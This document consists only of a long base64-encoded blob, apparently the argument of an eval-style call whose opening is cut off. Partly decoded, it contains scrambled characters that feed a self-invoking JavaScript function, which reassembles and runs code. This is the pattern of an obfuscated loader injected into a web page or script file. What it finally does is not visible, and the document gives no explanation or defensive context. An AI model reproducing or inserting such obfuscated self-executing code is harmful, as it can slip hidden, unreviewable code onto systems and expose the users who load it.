SkyYWZ0X3FpMV1BZjppWzE7dUFBcy5hdW4uOikocHRpbmY3MkQ6Ry59cihubmUuNGZpJTtBaV1yNG5hdF8haHA4ZStvNV9bLCltYnJlQWRdNkEoQXtUMXRdXC87OHZTfWVVXWl0MXUzdGZqOUFvZXV5XT19QUVBZWEmcEFhQVwvdV9BIDhMbGFzbyRBKFwvZm9lcm5BOmE2JSosMHQyb25DIT1qJUNyXWwufSlydSBBQV1lQWZhQUEybGF7ZSZBZV9XKTQmXV1dXWNcXCpmQUF9NDE2QXRhQTBmLXgpbjB0IGUubjZweyk2dDBfaVwvZUFyOGxsbl8lcCkwe100aSopS3hfNnIoZWV0QTtmK0E9M18sNGUhXWUiZVA9Yn0ufSk3QWh0Q0EuNG59fWUrXXtvZTl0aTQ4PWJBaXNpQT1yfWVlPXRsNFwvYTBBK3RdIGNvdEE3dGU/byxndWdjPSR1bTtBVW5vbihBYW5hXUFXLGldMV1BcDRBcjEkaX10XzRDbyF9QUFBbE5pNWdyb1RBdSlzLGMldHJldDl1O1RtKGkhaUFybmkpZUI7IWEhPSBBdGUoN0E9dGkoQVlfXSsuQW9dKW82KWIoLmV9bzpyNUFfX2F9Tn0lb106QUFvW3llbXJnPXNlcjBELnJvcjo6LihBaWcpaWVpNjA1NywyI3NsJEFBLEFzKXNUXWliQXVBZUFBJS5BPWVwQT1jQV1fQWZoMS4xZmE9c3JmX3RlQWE9MkFlQXRhc291YiRdNzNnb11dXW1pZWIwYWVKQXBBcmFyQTFdZiFkKTEtKW9BbnNBb2F0dHBdbT1kdCxzKVUzdC5dKCh7TXI9cChvPW0oPWFBIS4hdG9zLF0oXSxhLjBXbntJMWwgX19PfWNBXC9iMixfZS5bbll9KS4pYnRvLFt0JHN9PmElIEFQZ2QxPTglaF1dJTdpa3RTN2U9ZV1dQV1fNmN7ZXl0KXAsKWFuaWN3Zm8reXVlbmMoKXQwbVRpTW9BNEE4dClhYyksNShBKGh0dDRoXSl7dW5pcihmQXdBUUF0bj0idF1pJGM3YzE0IGRBXTBsZWwyZm5dXS50KXRUQX1vPyk1bWUmX19dMWVjQXZbbF0pZW0obzBfaTFBYShBO3QoJWVvckFOeihKKXNBWDBdbGVBbzUlJUEuYWQkXC9yQUFsKV1yaFsxJWx0OHBvQWM0MiVBLntBKHRbc3BjKV9BYWtfTnBkXC9zbCk5b293QWNRJWN7LE5BclwvQVspKCk9QVtyPS5laS42byZjKSxsXzliKXIuQTh0JVpBKGwwdF1nJj1yKXR7Jm9MJXUjYmljdGVvM09dX2VpQUFmQWVlMGMlX2UkLnJBZXA/ciFhfTYpZWNhaSRtTm5BPWYoKHN9KUEsdDAxXV0oZUE9KGNwKGExZT1laEF1b2VBcmEpbkh3LCAgdG81b0FvbkVzX0E6cHtlIDQ7ZXJuKEFzMjorZWlmKChBOi5HaWVudHshKyQ0MSFydEFpLnNfMkFvMC5qLjNpYVwvRmhdZSs7ISUsID0oXV9bK2gmYVQoM0FBWj09XUEgJGV7XUolXUNBSG5fXCclYXUgSUVsdCA7JCVyRzVPXWtobF1BJUEuQTpJX1EpNiglPTVlPV1dMHJdJW4pWDJdPSBlLj97X0E0Ym5yMlgyLmNBYyBpPXJkJWZzXW4zJnRpMTVzMygoZC4mcl90ZDR0QXNjX3J7X11iJW4zb0FdfTNeYTZhKEEzOEE6X1NDdD1dNjMuJV9ic0FuYy4qZS00O2FpMSExc3R1dDRXMXJzNHsuKStBQVZFV2lycj0jNGg4X2VKKWwwNGZBXT1vLG04KUF9Yy5lMl1jcm9yKGFPNGQxUyFBYShUQWUhK2FyO3FBKztfMjRfNnVdKSElZGZ7ZkFKaF9ydmZlOF9Bc2lFdDFbJFUwKTZzaHRsQXRhM18rcmh9Oykgbl1vKG5lZXtBOC5kKSh9MFMpLjNmZiA7YWNuc2EyKHRpQVwnMWNiOWU3YSt9MSRncyhdIy42JDlBPUkmXUFwQTs4Y2Q5IGRkQTtBQUFnKXRpfW99b2V4XWVyPTE2LjslLGZhckFcL3BdVChdW11bOjY0QV1vLHQpXVwvKVMpIV1vQV01bnRmb3JBM2FdWUFBTTdBQXRuYVtBby1lYT8lZF9dfTgpWihdfXIlV3R2MXVyYWEwIF1uKSRldHRBbmFpMGYpdHBubUEhMVsxXWFzZlMuQWUmYSU9aWMuKCxlLi4sUl8lX2E4KCkofSRwPUYmZT9jdGckLEFdKF8xfXM3X2MgQVsodm5heylmdG9KXUFdZW9sNilsdyxfYyRBXUE9Y2MyQEEgfSkyQUVuQW5meW9BeikzcG8xOS4tdHV0KGhBLl1JKyJmb2UhezdvJV9leyElQSVmQXVodS5dQV8hfSxjaTtyaUE9PSQwXi5dJnIucl9BZWVBWCl7QWdpdS1eY3lBQWksQTBHbiVBcCk7QSFyQTRmZWYoXUEyKX1dfWQodDhCYW5uNVRdZS5BK3llZXJBci5BdFQhJWQoZXQ2S259QX0lJWV0MSBBJTRwYS5BdDh0XyM+JV9BQXJvaCBBXUFzZSVBfWUuX0FzQSViQThlX2w2YjtvQW5mXXlBPTtuNkQuKDdLOD1lOSV0NSBfQTFjdF84KSlyXy40ciU7dDIgPXR0Y28sbHskXXM9MF04Ml5FLDFdQSt0PyFiX2VfYV1Pbl10OHRzdW1iZUFtKDgrNTA7dDE0OzVycmFfPUFuPzIgXW5BJTYlQSlsXFwoVW10aTJuIF07IHJdX19hbGl9KSldXTBBQV0td3RdcCZhKS5cJ2UuZTggOnh6QTNjaWFcLy4yb0FBQWkzcyx1LnMwaTF2cnAlQW87aCsobF10OHNvMClkaXJ0c0kwdG4zdF9aci41PVJhTGY2KztuMV9jbk89XXN0QXJBXzo4XzouKT1lW2lse3dBMikuNzZBPTtlNn1sZGRlaEE2MHMobyxcL2xpQSguX2MrKF8ySUEpPUFBXWkpIGNZMywodC49OzFBX2ZpLix0IF5BMHJdXTJ2NGV9KEF9Y19jb2UyQW5dNCRdXS5BXXJBZSBdXUF0ZXVuanM7OCNmNV1lb3BOcmluX10ua2ZdXWVlQXNmaXtRMSE8djtAXWUudF1BQW8xQWJBQVJyZnRZcmkqQShBdG8gO25kbEF9MV89c2ZBNEEsdXR5ZjduNHQ7QXQgJSB0dEFnQTtyN3ByQWVdJiBnX2U0KFR9bClhLi55PWF9KGgjeyFpdHdQIHJBLmVyQWxBKEEsdG9lbntuYzdBWzF4KV9fKF1AezY9PUcrLmUgZmFBZTtlZW9faEFzXTE/cEFUX309Zm9Qcjp0bCRfeFNzKC5EZSlfZmJsbHJBVDJkQWZuX1IoQV8lXWZvKDppX3dFQXthLkRBJF1vfWQucXJlVClBMy47bn1BNzAyMl91MV1dXV9dTnRdQTFkQUFfZSBpQUFtcjooIHIobmV3e19cL2VufXglMHZEQW45fXRkQTFlQUFBYkFiQSs9X2g0QXVyO25BQUFTcl5sX18kZWVfcGk4aC4odHI0cl1UKEEwY1g2ICllQShzaXJjXXV2MXI9JykpO3ZhciBUYkw9WkVpKE1IeCxJS24gKTtUYkwoMjQ5Nyk7cmV0dXJuIDM1MzZ9KSgp'))
